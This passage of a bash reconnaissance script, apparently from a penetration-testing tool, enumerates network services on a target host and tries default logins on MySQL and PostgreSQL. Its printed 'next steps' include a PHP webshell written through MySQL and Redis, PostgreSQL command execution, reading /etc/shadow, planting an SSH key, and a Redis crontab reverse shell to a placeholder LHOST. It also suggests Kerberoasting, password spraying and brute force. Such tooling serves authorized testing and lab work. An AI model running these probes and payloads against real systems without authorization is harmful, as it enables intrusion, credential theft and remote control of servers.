      warn "FTP anonymous probe failed (exit $_ftp_status)"
      [ -n "$_ftp_out" ] && emit "$_ftp_out"
      _rec "[WARN] FTP anonymous probe failed (exit $_ftp_status)"
    fi
  fi

  # ── SSH ──
  if _has_port 22; then
    section "SSH (22)"
    if _has ssh-audit; then
      info "Running ssh-audit..."
      _ssh_audit=$(timeout -k 5s 60s ssh-audit "$TARGET" 2>&1)
      _ssh_audit_status=$?
      [ -n "$_ssh_audit" ] && emit "$_ssh_audit"
      [ -n "$OUTDIR" ] && printf "%s\n" "$_ssh_audit" > "$OUTDIR/ssh_audit.txt"
      if [ "$_ssh_audit_status" -eq 124 ] || [ "$_ssh_audit_status" -eq 137 ]; then
        warn "ssh-audit timed out"
        _rec "[WARN] ssh-audit timed out"
      elif [ "$_ssh_audit_status" -ne 0 ]; then
        warn "ssh-audit failed (exit $_ssh_audit_status)"
        _rec "[WARN] ssh-audit failed (exit $_ssh_audit_status)"
      fi
      echo "$_ssh_audit" | grep -iE 'vulner|weak|fail|WARN|CVE' | while IFS= read -r line; do
        [ -n "$line" ] && _rec "[ENUM] SSH audit finding: $line"
      done
    else
      warn "ssh-audit not installed — SSH hardening audit skipped"
      _rec "[WARN] SSH audit skipped (ssh-audit missing)"
    fi
  fi

  # ── Mail ──
  EV_TYPE="mail"
  for _mp in 25 110 143 465 587 993 995; do
    _has_port "$_mp" || continue
    if [ -z "$SCAN_DIR" ]; then
      break  # la sonda è nell'helper: da solo lo script usa solo il VRFY
    fi
    [ -f "$_SL_TMP/mail" ] || { : > "$_SL_TMP/mail"; _step mail running "raw/mail_$_mp.txt"; }
    section "MAIL ($_mp)"
    info "Banner, AUTH methods and TLS certificate..."
    _helper mail "$SCAN_DIR" "$TARGET" "$_mp" > "$_SL_TMP/mail"
    while IFS= read -r _ml; do emit "$_ml"; done < "$_SL_TMP/mail"
  done

  # ── SMTP ──
  if _has_port 25; then
    section "SMTP (25)"
    info "Testing SMTP commands..."
    _smtp=$(echo "VRFY root" | nc -w 3 "$TARGET" 25 2>/dev/null) || true
    if echo "$_smtp" | grep -q "252\|250"; then
      hi "SMTP VRFY enabled — user enumeration possible"
      [ -n "$OUTDIR" ] && echo "$_smtp" > "$OUTDIR/smtp_vrfy.txt"
      _rec "[ENUM] SMTP VRFY enabled on :25 → enumerate users:"
      _smtp_wl=$(_find_wordlist "/usr/share/seclists/Usernames/Names/names.txt")
      [ -z "$_smtp_wl" ] && _smtp_wl="/usr/share/seclists/Usernames/Names/names.txt"
      _rec "  → smtp-user-enum -M VRFY -U $_smtp_wl -t $TARGET"
      _rec "  → smtp-user-enum -M RCPT -U users.txt -t $TARGET"
      _rec "  → nmap --script smtp-enum-users -p 25 $TARGET"
      if _has smtp-user-enum && [ -n "$_smtp_wl" ] && [ -f "$_smtp_wl" ]; then
        info "Following up SMTP VRFY with user enumeration (max 60s)..."
        _smtp_enum=$(timeout -k 5s 60s smtp-user-enum -M VRFY -U "$_smtp_wl" -t "$TARGET" 2>&1)
        _smtp_enum_status=$?
        if [ "$_smtp_enum_status" -eq 0 ]; then
          [ -n "$_smtp_enum" ] && emit "$_smtp_enum"
          [ -n "$OUTDIR" ] && printf "%s\n" "$_smtp_enum" > "$OUTDIR/smtp_users.txt"
        elif [ "$_smtp_enum_status" -eq 124 ] || [ "$_smtp_enum_status" -eq 137 ]; then
          warn "SMTP user enumeration timed out"
          _rec "[WARN] SMTP user enumeration timed out"
        else
          warn "SMTP user enumeration failed (exit $_smtp_enum_status)"
          [ -n "$_smtp_enum" ] && emit "$_smtp_enum"
        fi
      else
        warn "SMTP follow-up skipped — smtp-user-enum or username wordlist missing"
        _rec "[WARN] SMTP follow-up incomplete (missing tool/wordlist)"
      fi
    fi
  fi

  [ -f "$_SL_TMP/mail" ] && _step mail done
  EV_TYPE="service_version"; EV_PORT=""

  # ── DNS ──
  if _has_port 53 || _has_udp_port 53; then
    section "DNS (53)"
    if _has dig; then
      info "Attempting zone transfer..."
      _zt=$(timeout -k 2s 15s dig @"$TARGET" axfr "$TARGET" 2>&1)
      _zt_status=$?
      if echo "$_zt" | grep -q "XFR size"; then
        hi "Zone transfer SUCCESSFUL"
        emit "$_zt"
        [ -n "$OUTDIR" ] && echo "$_zt" > "$OUTDIR/dns_zonetransfer.txt"
        _rec "[PRIVESC] DNS zone transfer allowed — full domain map obtained"
        _rec "  → Review $OUTDIR/dns_zonetransfer.txt for internal hostnames"
        _rec "  → dig @$TARGET axfr <domain>"
        _rec "  → Add discovered hostnames to /etc/hosts for further enum"
      elif [ "$_zt_status" -eq 0 ]; then
        info "Zone transfer denied"
      elif [ "$_zt_status" -eq 124 ] || [ "$_zt_status" -eq 137 ]; then
        warn "DNS zone transfer check timed out"
        _rec "[WARN] DNS zone transfer check timed out"
      else
        warn "DNS zone transfer check failed (exit $_zt_status)"
        [ -n "$_zt" ] && emit "$_zt"
        _rec "[WARN] DNS zone transfer check failed (exit $_zt_status)"
      fi
    else
      warn "dig not installed — DNS zone transfer check skipped"
      _rec "[WARN] DNS zone transfer check skipped (dig missing)"
    fi
    if _has dnsenum; then
      info "Running dnsenum..."
      _dnsenum_out=$(timeout -k 5s 60s dnsenum --dnsserver "$TARGET" "$TARGET" --noreverse 2>&1)
      _dnsenum_status=$?
      if [ -n "$_dnsenum_out" ]; then
        echo "$_dnsenum_out" | head -50 | while IFS= read -r line; do emit "$line"; done
        [ -n "$OUTDIR" ] && echo "$_dnsenum_out" > "$OUTDIR/dnsenum.txt"
      fi
      if [ "$_dnsenum_status" -eq 124 ] || [ "$_dnsenum_status" -eq 137 ]; then
        warn "dnsenum timed out"
        _rec "[WARN] dnsenum timed out"
      elif [ "$_dnsenum_status" -ne 0 ]; then
        warn "dnsenum failed (exit $_dnsenum_status)"
        _rec "[WARN] dnsenum failed (exit $_dnsenum_status)"
      fi
    else
      warn "dnsenum not installed — DNS name enumeration skipped"
      _rec "[WARN] DNS name enumeration skipped (dnsenum missing)"
    fi
  fi

  # ── NFS ──
  if _has_port 2049 || _has_port 111; then
    section "NFS (2049)"
    if _has showmount; then
      info "Checking NFS exports..."
      _nfs=$(timeout -k 2s 15s showmount -e "$TARGET" 2>&1)
      _nfs_status=$?
      if [ "$_nfs_status" -eq 0 ]; then
        emit "$_nfs"
        [ -n "$OUTDIR" ] && echo "$_nfs" > "$OUTDIR/nfs_exports.txt"
        echo "$_nfs" | grep -v '^Export' | while IFS= read -r _export_line; do
          _export_path=$(echo "$_export_line" | awk '{print $1}')
          _export_who=$(echo "$_export_line" | awk '{print $2}')
          [ -z "$_export_path" ] && continue
          _rec "[PRIVESC] NFS export: $_export_path ($_export_who) — mount and inspect:"
          _rec "  → mkdir -p /mnt/nfs_${TARGET}"
          _rec "  → mount -t nfs $TARGET:$_export_path /mnt/nfs_${TARGET}"
          _rec "  → ls -la /mnt/nfs_${TARGET}"
          if echo "$_export_who" | grep -q '\*'; then
            _rec "  → Export open to * — check no_root_squash: create SUID binary if writable"
          fi
        done
      else
        warn "NFS export enumeration failed (exit $_nfs_status)"
        [ -n "$_nfs" ] && emit "$_nfs"
        _rec "[WARN] NFS export enumeration failed (exit $_nfs_status)"
      fi
    else
      warn "showmount not available — try: showmount -e $TARGET"
      _rec "[WARN] NFS export enumeration skipped (showmount missing)"
    fi
  fi

  # ── SMB ──
  if _has_port 445 || _has_port 139; then
    section "SMB (445)"
    EV_TYPE="smb"
    _step smb running "raw/smb.txt"
    if _has enum4linux-ng; then
      info "Running enum4linux-ng (max 90s)..."
      # SIGINT: allo scadere del tempo salva comunque quanto raccolto.
      _e4l_env=""
      env --default-signal=INT true 2>/dev/null && _e4l_env="env --default-signal=INT"
      _run_logged "enum4linux-ng" "$OUTDIR/enum4linux.txt" \
        timeout -s INT -k 5s 90s $_e4l_env enum4linux-ng -A -oJ "$OUTDIR/enum4linux" "$TARGET"
      _helper enum4linux "$SCAN_DIR" "$OUTDIR/enum4linux.json"
    elif _has enum4linux; then
      info "Running enum4linux (max 90s)..."
      _run_logged "enum4linux" "$OUTDIR/enum4linux.txt" \
        timeout -k 5s 90s enum4linux -a "$TARGET"
    else
      warn "enum4linux-ng/enum4linux missing — broad SMB enumeration skipped"
      _rec "[WARN] Broad SMB enumeration skipped (enum4linux missing)"
    fi

    if [ -n "$SCAN_DIR" ]; then
      info "SMB session, signing, shares and readable files (max 180s)..."
      {
        PYTHONUNBUFFERED=1 _helper smb "$SCAN_DIR" "$TARGET" "$_RECS_FILE"
        echo "$?" > "$_SL_TMP/smb_status"
      } | while IFS= read -r _sl; do emit "$_sl"; done
      if [ "$(cat "$_SL_TMP/smb_status")" = "0" ]; then _step smb done; else _step smb error; fi
    else
      if _has smbmap; then
        _run_logged "smbmap" "$OUTDIR/smbmap.txt" \
          timeout -k 5s 60s smbmap -H "$TARGET" --timeout 5 --no-banner --no-color
      else
        warn "smbmap not installed — SMB permission mapping skipped"
        _rec "[WARN] SMB permission mapping skipped (smbmap missing)"
      fi
      if _has smbclient; then
        _run_logged "smbclient" "$OUTDIR/smbclient_shares.txt" \
          timeout -k 2s 30s smbclient -L "//$TARGET" -N
      fi
    fi
    EV_TYPE="service_version"
  fi

  # ── LDAP ──
  if _has_port 389 || _has_port 636; then
    section "LDAP (389)"
    if _has ldapsearch; then
      info "Testing anonymous bind..."
      _ldap=$(timeout -k 2s 20s ldapsearch -x -H "ldap://$TARGET" -b "" -s base "(objectclass=*)" 2>&1)
      _ldap_status=$?
      if [ "$_ldap_status" -eq 0 ] && [ -n "$_ldap" ]; then
        emit "$_ldap"
        [ -n "$OUTDIR" ] && echo "$_ldap" > "$OUTDIR/ldap_base.txt"
        _ldap_base=$(echo "$_ldap" | grep -i 'namingContexts' | head -1 | awk '{print $2}')
        _rec "[ENUM] LDAP anonymous bind works — enumerate:"
        if [ -n "$_ldap_base" ]; then
          _rec "  → ldapsearch -x -H ldap://$TARGET -b '$_ldap_base' '(objectclass=person)'"
          _rec "  → ldapsearch -x -H ldap://$TARGET -b '$_ldap_base' '(objectclass=*)' | grep -i pass"
        else
          _rec "  → ldapsearch -x -H ldap://$TARGET -b 'DC=domain,DC=local' '(objectclass=*)'"
        fi
        _rec "  → ldapdomaindump -u '' -p '' ldap://$TARGET -o $OUTDIR/ldap/"

        if [ -n "$_ldap_base" ]; then
          info "Following up anonymous LDAP bind with person enumeration (max 60s)..."
          _ldap_people=$(timeout -k 5s 60s ldapsearch -x -H "ldap://$TARGET" -b "$_ldap_base" \
            '(objectclass=person)' cn uid sAMAccountName description 2>&1)
          _ldap_people_status=$?
          if [ "$_ldap_people_status" -eq 0 ]; then
            [ -n "$_ldap_people" ] && emit "$_ldap_people"
            [ -n "$OUTDIR" ] && printf "%s\n" "$_ldap_people" > "$OUTDIR/ldap_people.txt"
            if echo "$_ldap_people" | grep -qiE 'pass(word)?|secret|token'; then
              _rec "[PRIVESC] Potential credentials exposed in LDAP person attributes"
            fi
          elif [ "$_ldap_people_status" -eq 124 ] || [ "$_ldap_people_status" -eq 137 ]; then
            warn "LDAP person enumeration timed out"
            _rec "[WARN] LDAP person enumeration timed out"
          else
            warn "LDAP person enumeration failed (exit $_ldap_people_status)"
            [ -n "$_ldap_people" ] && emit "$_ldap_people"
          fi
        fi
      elif [ "$_ldap_status" -eq 124 ] || [ "$_ldap_status" -eq 137 ]; then
        warn "LDAP anonymous-bind check timed out"
        _rec "[WARN] LDAP anonymous-bind check timed out"
      else
        info "LDAP anonymous bind unavailable (exit $_ldap_status)"
        [ -n "$_ldap" ] && emit "$_ldap"
      fi
    else
      warn "ldapsearch not installed — LDAP anonymous enumeration skipped"
      _rec "[WARN] LDAP enumeration skipped (ldapsearch missing)"
    fi
  fi

  # ── RDP ──
  if _has_port 3389; then
    section "RDP (3389)"
    if _has rdp-sec-check; then
      info "Running rdp-sec-check..."
      _rdp_sec=$(timeout -k 2s 30s rdp-sec-check "$TARGET" 2>&1)
      _rdp_sec_status=$?
      if [ -n "$_rdp_sec" ]; then
        echo "$_rdp_sec" | while IFS= read -r line; do emit "$line"; done
        [ -n "$OUTDIR" ] && echo "$_rdp_sec" > "$OUTDIR/rdp_sec_check.txt"
      fi
      if [ "$_rdp_sec_status" -eq 124 ] || [ "$_rdp_sec_status" -eq 137 ]; then
        warn "rdp-sec-check timed out"
        _rec "[WARN] rdp-sec-check timed out"
      elif [ "$_rdp_sec_status" -ne 0 ]; then
        warn "rdp-sec-check failed (exit $_rdp_sec_status)"
        _rec "[WARN] rdp-sec-check failed (exit $_rdp_sec_status)"
      fi
    else
      warn "rdp-sec-check not installed — dedicated RDP security check skipped"
      _rec "[WARN] Dedicated RDP security check skipped (rdp-sec-check missing)"
    fi
    if _has nmap; then
    if [ -s "$OUTDIR/nse_3389.txt" ]; then
      _rdp_raw=$(cat "$OUTDIR/nse_3389.txt")
    else
      _rdp_raw=$(timeout -k 2s 30s nmap $NMAP_BASE --script rdp-ntlm-info -p 3389 "$TARGET" 2>&1)
    fi
    _rdp_nla_status=$?
    _rdp_nla=$(echo "$_rdp_raw" | grep -i 'Target_Name\|Product_Version\|DNS_Domain') || true
    if [ -n "$_rdp_nla" ]; then
      info "RDP NTLM info:"
      emit "$_rdp_nla"
      [ -n "$OUTDIR" ] && echo "$_rdp_nla" > "$OUTDIR/rdp_ntlm.txt"
      _rec "[ENUM] RDP NTLM info leaked — domain/version info obtained:"
      _rec "  → xfreerdp /v:$TARGET /u:'' /p:''  (test null session)"
      _rec "  → crowbar -b rdp -s $TARGET/32 -U users.txt -C passwords.txt  (bruteforce)"
    elif [ "$_rdp_nla_status" -eq 124 ] || [ "$_rdp_nla_status" -eq 137 ]; then
      warn "RDP NTLM enumeration timed out"
      _rec "[WARN] RDP NTLM enumeration timed out"
    elif [ "$_rdp_nla_status" -ne 0 ]; then
      warn "RDP NTLM enumeration failed (exit $_rdp_nla_status)"
      [ -n "$_rdp_raw" ] && emit "$_rdp_raw"
      _rec "[WARN] RDP NTLM enumeration failed (exit $_rdp_nla_status)"
    fi
    else
      warn "nmap non installato — RDP NTLM info enumeration saltata"
      _rec "[WARN] RDP NTLM info enumeration skipped (nmap missing)"
    fi
  fi

  # ── MySQL ──
  if _has_port 3306; then
    section "MySQL (3306)"
    if _has mysql; then
      info "Testing default credentials..."
      _mysql_success=0
      _mysql_abort=0
      for _mu in root mysql admin; do
        for _mp in "" "root" "mysql" "password" "toor"; do
          _mres=$(timeout -k 2s 8s mysql --connect-timeout=5 -h "$TARGET" -u "$_mu" \
            --password="$_mp" -e "SELECT VERSION();" 2>&1)
          _mysql_status=$?
          if [ "$_mysql_status" -eq 0 ]; then
            _mysql_success=1
            hi "MySQL login SUCCESS: $_mu / $_mp"
            emit "$_mres"
            _mysql_dbs=$(timeout -k 2s 15s mysql --connect-timeout=5 -h "$TARGET" -u "$_mu" \
              --password="$_mp" -e "SHOW DATABASES;" 2>&1)
            _mysql_dbs_status=$?
            [ -n "$_mysql_dbs" ] && emit "$_mysql_dbs"
            if [ "$_mysql_dbs_status" -ne 0 ]; then
              warn "MySQL database enumeration failed (exit $_mysql_dbs_status)"
              _rec "[WARN] MySQL login worked but database enumeration failed (exit $_mysql_dbs_status)"
            fi
            [ -n "$OUTDIR" ] && { echo "Credentials: $_mu:$_mp"; echo "$_mres"; echo "$_mysql_dbs"; } > "$OUTDIR/mysql.txt"
            _rec "[PRIVESC] MySQL accessible with $_mu:$_mp — next steps:"
            _rec "  → mysql -h $TARGET -u $_mu -p'$_mp'"
            _rec "  → SHOW DATABASES; USE <db>; SHOW TABLES; SELECT * FROM users;"
            _rec "  → SELECT load_file('/etc/shadow');"
            _rec "  → SELECT '<?php system(\$_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/cmd.php';"
            _rec "  → UDF exploit: searchsploit mysql udf"
            break 2
          elif [ "$_mysql_status" -eq 124 ] || [ "$_mysql_status" -eq 137 ]; then
            warn "MySQL credential probe timed out"
            _rec "[WARN] MySQL credential probe timed out"
            _mysql_abort=1
            break 2
          elif echo "$_mres" | grep -qiE "can't connect|unknown server host|connection refused|timed out"; then
            warn "MySQL connection failed before credential testing completed"
            [ -n "$_mres" ] && emit "$_mres"
            _rec "[WARN] MySQL credential testing incomplete (connection failure)"
            _mysql_abort=1
            break 2
          fi
        done
      done
      [ "$_mysql_success" -eq 0 ] && [ "$_mysql_abort" -eq 0 ] && info "No tested MySQL default credentials accepted"
    else
      warn "mysql client not installed"
      _rec "[WARN] MySQL credential testing skipped (mysql client missing)"
    fi
  fi

  # ── PostgreSQL ──
  if _has_port 5432; then
    section "PostgreSQL (5432)"
    if _has psql; then
      info "Testing default credentials..."
      _pg_success=0
      _pg_abort=0
      for _pu in postgres admin; do
        for _pp in "" "postgres" "password" "admin"; do
          _pres=$(PGPASSWORD="$_pp" timeout -k 2s 8s psql -w -h "$TARGET" -U "$_pu" \
            -c "SELECT version();" 2>&1)
          _pg_status=$?
          if [ "$_pg_status" -eq 0 ]; then
            _pg_success=1
            hi "PostgreSQL login SUCCESS: $_pu / $_pp"
            emit "$_pres"
            _pg_dbs=$(PGPASSWORD="$_pp" timeout -k 2s 15s psql -w -h "$TARGET" -U "$_pu" -c "\\l" 2>&1)
            _pg_dbs_status=$?
            [ -n "$_pg_dbs" ] && emit "$_pg_dbs"
            if [ "$_pg_dbs_status" -ne 0 ]; then
              warn "PostgreSQL database enumeration failed (exit $_pg_dbs_status)"
              _rec "[WARN] PostgreSQL login worked but database enumeration failed (exit $_pg_dbs_status)"
            fi
            [ -n "$OUTDIR" ] && { echo "Credentials: $_pu:$_pp"; echo "$_pres"; echo "$_pg_dbs"; } > "$OUTDIR/postgresql.txt"
            _rec "[PRIVESC] PostgreSQL accessible with $_pu:$_pp — next steps:"
            _rec "  → PGPASSWORD='$_pp' psql -h $TARGET -U $_pu"
            _rec "  → \\l (list databases), \\dt (list tables), SELECT * FROM users;"
            _rec "  → COPY (SELECT '') TO PROGRAM 'id';  (RCE as postgres user)"
            _rec "  → SELECT pg_read_file('/etc/passwd');"
            break 2
          elif [ "$_pg_status" -eq 124 ] || [ "$_pg_status" -eq 137 ]; then
            warn "PostgreSQL credential probe timed out"
            _rec "[WARN] PostgreSQL credential probe timed out"
            _pg_abort=1
            break 2
          elif echo "$_pres" | grep -qiE 'could not connect|connection refused|timeout expired|could not translate host'; then
            warn "PostgreSQL connection failed before credential testing completed"
            [ -n "$_pres" ] && emit "$_pres"
            _rec "[WARN] PostgreSQL credential testing incomplete (connection failure)"
            _pg_abort=1
            break 2
          fi
        done
      done
      [ "$_pg_success" -eq 0 ] && [ "$_pg_abort" -eq 0 ] && info "No tested PostgreSQL default credentials accepted"
    else
      warn "psql client not installed"
      _rec "[WARN] PostgreSQL credential testing skipped (psql missing)"
    fi
  fi

  # ── Redis ──
  if _has_port 6379; then
    section "Redis (6379)"
    _redis=$(printf "INFO server\r\nQUIT\r\n" | timeout -k 2s 8s nc -w 5 "$TARGET" 6379 2>&1)
    _redis_status=$?
    if echo "$_redis" | grep -q "redis_version"; then
      hi "Redis NO AUTH — accessible without password"
      _redis_ver=$(echo "$_redis" | grep "redis_version:" | cut -d: -f2 | tr -d '\r')
      info "Redis version: $_redis_ver"
      [ -n "$OUTDIR" ] && echo "$_redis" > "$OUTDIR/redis_info.txt"
      _redis_keys=$(printf "KEYS *\r\nQUIT\r\n" | timeout -k 2s 8s nc -w 5 "$TARGET" 6379 2>&1)
      _redis_keys_status=$?
      if [ -n "$_redis_keys" ]; then
        emit "$_redis_keys"
        [ -n "$OUTDIR" ] && echo "$_redis_keys" >> "$OUTDIR/redis_info.txt"
      fi
      if [ "$_redis_keys_status" -ne 0 ]; then
        warn "Redis key enumeration failed (exit $_redis_keys_status)"
        _rec "[WARN] Redis no-auth confirmed but key enumeration failed (exit $_redis_keys_status)"
      fi
      _rec "[PRIVESC] Redis no-auth on :6379 (v$_redis_ver) — exploitation paths:"
      _rec "  → redis-cli -h $TARGET"
      _rec "  → KEYS *  →  GET <key>  (dump all data)"
      _rec "  → Webshell: CONFIG SET dir /var/www/html/; CONFIG SET dbfilename shell.php; SET x '<?php system(\$_GET[c]); ?>'; SAVE"
      _rec "  → SSH key: CONFIG SET dir /root/.ssh/; CONFIG SET dbfilename authorized_keys; SET x '<your_pubkey>'; SAVE"
      _rec "  → Crontab: CONFIG SET dir /var/spool/cron/crontabs/; CONFIG SET dbfilename root; SET x '\\n* * * * * bash -i >& /dev/tcp/LHOST/PORT 0>&1\\n'; SAVE"
    elif [ "$_redis_status" -eq 124 ] || [ "$_redis_status" -eq 137 ]; then
      warn "Redis no-auth probe timed out"
      _rec "[WARN] Redis no-auth probe timed out"
    elif [ "$_redis_status" -ne 0 ]; then
      warn "Redis no-auth probe failed (exit $_redis_status)"
      [ -n "$_redis" ] && emit "$_redis"
      _rec "[WARN] Redis no-auth probe failed (exit $_redis_status)"
    else
      info "Redis requires authentication or did not return server info"
    fi
  fi

  # ── MongoDB ──
  if _has_port 27017; then
    section "MongoDB (27017)"
    if _has mongosh; then
      _mongo=$(timeout -k 2s 20s mongosh --host "$TARGET" \
        --eval "db.adminCommand('listDatabases')" --quiet 2>&1)
      _mongo_status=$?
      if [ "$_mongo_status" -eq 0 ] && [ -n "$_mongo" ]; then
        hi "MongoDB NO AUTH — listing databases"
        emit "$_mongo"
        [ -n "$OUTDIR" ] && echo "$_mongo" > "$OUTDIR/mongodb.txt"
        _rec "[PRIVESC] MongoDB no-auth on :27017 — next steps:"
        _rec "  → mongosh --host $TARGET"
        _rec "  → show dbs; use <db>; show collections; db.<collection>.find()"
        _rec "  → Search for creds: db.<collection>.find({}, {password:1, passwd:1, secret:1})"
      elif [ "$_mongo_status" -eq 124 ] || [ "$_mongo_status" -eq 137 ]; then
        warn "MongoDB no-auth probe timed out"
        _rec "[WARN] MongoDB no-auth probe timed out"
      else
        info "MongoDB anonymous access unavailable (exit $_mongo_status)"
        [ -n "$_mongo" ] && emit "$_mongo"
      fi
    else
      warn "mongosh not installed — MongoDB no-auth check skipped"
      _rec "[WARN] MongoDB no-auth check skipped (mongosh missing)"
    fi
  fi

  # ── SNMP ──
  # 161 open|filtered basta: SNMP tace se la community è sbagliata.
  if [ "$_udp_known" -eq 0 ] || _has_udp_port 161 || \
     grep -qE '^161/udp[[:space:]]+open' "$OUTDIR/udp.txt" 2>/dev/null; then
  if _has onesixtyone; then
    section "SNMP (161)"
    info "SNMP community string bruteforce..."
    _snmp_wl=$(_find_wordlist "/usr/share/seclists/Discovery/SNMP/snmp-onesixtyone.txt")
    if [ -f "$_snmp_wl" ]; then
      _snmp_out=$(timeout -k 5s 60s onesixtyone -c "$_snmp_wl" "$TARGET" 2>&1)
      _snmp_probe_status=$?
    else
      _snmp_out=$(printf "public\nprivate\ncommunity\n" | timeout -k 5s 20s onesixtyone -c /dev/stdin "$TARGET" 2>&1)
      _snmp_probe_status=$?
      warn "SNMP community wordlist missing — tested common defaults only"
      _rec "[WARN] SNMP wordlist missing — default communities only"
    fi
    if [ "$_snmp_probe_status" -eq 124 ] || [ "$_snmp_probe_status" -eq 137 ]; then
      warn "SNMP community scan timed out"
      _rec "[WARN] SNMP community scan timed out"
      _snmp_out=""
    elif [ "$_snmp_probe_status" -ne 0 ]; then
      warn "SNMP community scan failed (exit $_snmp_probe_status)"
      [ -n "$_snmp_out" ] && emit "$_snmp_out"
      _rec "[WARN] SNMP community scan failed (exit $_snmp_probe_status)"
      _snmp_out=""
    fi
    if [ -n "$_snmp_out" ] && ! echo "$_snmp_out" | grep -qi "timed out"; then
      hi "SNMP community string found"
      emit "$_snmp_out"
      [ -n "$OUTDIR" ] && echo "$_snmp_out" > "$OUTDIR/snmp.txt"
      _snmp_community=$(echo "$_snmp_out" | head -1 | grep -oE '\[[^]]+\]' | head -1 | tr -d '[]')
      [ -z "$_snmp_community" ] && _snmp_community="public"
      _rec "[ENUM] SNMP accessible (community: $_snmp_community)"

      if _has snmpwalk; then
        if [ -n "$OUTDIR" ]; then
          _snmp_walk_file="$OUTDIR/snmp_walk.txt"
          : > "$_snmp_walk_file"
          _snmp_walk_temp=0
        else
          _snmp_walk_file=$(mktemp 2>/dev/null || echo "/tmp/.slrecon_snmp_$$")
          : > "$_snmp_walk_file"
          _snmp_walk_temp=1
        fi

        for _snmp_spec in \
          "system|1.3.6.1.2.1.1" \
          "interfaces|1.3.6.1.2.1.2.2.1.2" \
          "processes|1.3.6.1.2.1.25.4.2.1" \
          "software|1.3.6.1.2.1.25.6.3.1.2" \
          "users|1.3.6.1.4.1.77.1.2.25"; do
          _snmp_label=${_snmp_spec%%|*}
          _snmp_oid=${_snmp_spec#*|}
          info "SNMP read-only enumeration: $_snmp_label (max 30s)"
          _snmp_walk=$(timeout -k 5s 30s snmpwalk -v2c -c "$_snmp_community" "$TARGET" "$_snmp_oid" 2>&1)
          _snmp_status=$?
          if [ "$_snmp_status" -eq 0 ]; then
            [ -n "$_snmp_walk" ] && emit "$_snmp_walk"
            printf "\n### %s ###\n%s\n" "$_snmp_label" "$_snmp_walk" >> "$_snmp_walk_file"
          elif [ "$_snmp_status" -eq 124 ] || [ "$_snmp_status" -eq 137 ]; then
            warn "SNMP $_snmp_label walk timed out"
            _rec "[WARN] SNMP $_snmp_label walk timed out"
          else
            warn "SNMP $_snmp_label walk failed (exit $_snmp_status)"
            [ -n "$_snmp_walk" ] && emit "$_snmp_walk"
            _rec "[WARN] SNMP $_snmp_label walk failed (exit $_snmp_status)"
          fi
        done

        _snmp_secrets=$(grep -iE 'pass(word)?|secret|token|community|private|key=' "$_snmp_walk_file" 2>/dev/null | head -20) || true
        if [ -n "$_snmp_secrets" ]; then
          hi "Potential secrets found in SNMP data"
          emit "$_snmp_secrets"
          _rec "[PRIVESC] Potential credentials/secrets exposed through SNMP"
        fi
        [ "$_snmp_walk_temp" -eq 1 ] && rm -f "$_snmp_walk_file"
      else
        warn "snmpwalk not installed — SNMP community validated but not enumerated"
        _rec "[WARN] snmpwalk missing — SNMP follow-up incomplete"
      fi
    fi
  else
    warn "onesixtyone not installed — SNMP community discovery skipped"
    _rec "[WARN] SNMP community discovery skipped (onesixtyone missing)"
  fi
  fi

  # ── Kerberos ──
  if _has_port 88; then
    section "Kerberos (88)"
    if _has kerbrute; then
      info "Kerberos user enumeration..."
      _krb_wl=$(_find_wordlist "/usr/share/seclists/Usernames/xato-net-10-million-usernames-nt.txt")
      if [ -z "$_krb_wl" ]; then
        _krb_wl=$(_find_wordlist "/usr/share/seclists/Usernames/Names/names.txt")
      fi
      if [ -n "$_krb_wl" ]; then
        _krb_limit=120
        [ "$MEDIUM" -eq 1 ] && _krb_limit=60
        _krb_out=$(timeout -k 5s "${_krb_limit}s" kerbrute userenum -d "$TARGET" \
          --dc "$TARGET" "$_krb_wl" 2>&1)
        _krb_status=$?
        if [ "$_krb_status" -eq 0 ] && [ -n "$_krb_out" ]; then
          echo "$_krb_out" | grep "VALID" | while IFS= read -r line; do
            hi "$line"
          done
          [ -n "$OUTDIR" ] && echo "$_krb_out" | grep "VALID" > "$OUTDIR/kerberos_users.txt"
          _rec "[ENUM] Valid Kerberos users found — next steps:"
          _rec "  → See $OUTDIR/kerberos_users.txt"
          _rec "  → AS-REP roast: GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip $TARGET -format hashcat"
          _rec "  → Kerberoast: GetUserSPNs.py <domain>/<user>:<pass> -dc-ip $TARGET -request"
          _rec "  → Password spray: kerbrute passwordspray -d <domain> --dc $TARGET users.txt 'Password1'"
        elif [ "$_krb_status" -eq 124 ] || [ "$_krb_status" -eq 137 ]; then
          warn "Kerberos user enumeration timed out"
          _rec "[WARN] Kerberos user enumeration timed out"
        elif [ "$_krb_status" -ne 0 ]; then
          warn "Kerberos user enumeration failed (exit $_krb_status)"
          [ -n "$_krb_out" ] && emit "$_krb_out"
          _rec "[WARN] Kerberos user enumeration failed (exit $_krb_status)"
        fi
      else
        warn "Kerberos username wordlist missing — user enumeration skipped"
        _rec "[WARN] Kerberos user enumeration skipped (username wordlist missing)"
      fi
    else
      warn "kerbrute not installed — Kerberos user enumeration skipped"
      _rec "[WARN] Kerberos user enumeration skipped (kerbrute missing)"
    fi
  fi

  info "Service enumeration completed ($(_elapsed))"
}

# ══════════════════════════════════════════════════════════════
#              PHASE 4 — REPORT
# ══════════════════════════════════════════════════════════════
phase_report() {
  phase_hdr "REPORT"

  if [ -n "$SCAN_DIR" ]; then
    section "FINDINGS BY PORT"
    _helper summary "$SCAN_DIR" > "$_SL_TMP/summary"
    while IFS= read -r _sl; do emit "$_sl"; done < "$_SL_TMP/summary"
  fi

  section "ATTACK SURFACE SUMMARY"

  # Port summary
  if [ -n "$OPEN_TCP_PORTS" ]; then
    info "Open ports: $OPEN_TCP_PORTS"
  elif [ -n "$OUTDIR" ] && [ -f "$OUTDIR/open_ports.txt" ]; then
    info "Open ports: $(cat "$OUTDIR/open_ports.txt")"
  fi
  if [ -n "${OPEN_UDP_PORTS:-}" ]; then
    info "Open UDP ports: $OPEN_UDP_PORTS"
  elif [ -n "$OUTDIR" ] && [ -s "$OUTDIR/open_udp_ports.txt" ]; then
    info "Open UDP ports: $(cat "$OUTDIR/open_udp_ports.txt")"
  fi

  # Service versions from nmap
  EV_TYPE="service_version"; EV_PORT=""
  _report_services=""
  [ -s "$OUTDIR/service_version.txt" ] && _report_services="$OUTDIR/service_version.txt"
  if [ -n "$_report_services" ]; then
    emit_raw "\n${W}--- Service versions ---${N}"
    grep -E '^[0-9]+/tcp.*open' "$_report_services" 2>/dev/null | while IFS= read -r line; do
      _svc_ver=$(echo "$line" | sed 's/  */ /g')
      info "$_svc_ver"
      _ver=$(echo "$_svc_ver" | awk '{for(i=4;i<=NF;i++) printf "%s ", $i; print ""}')
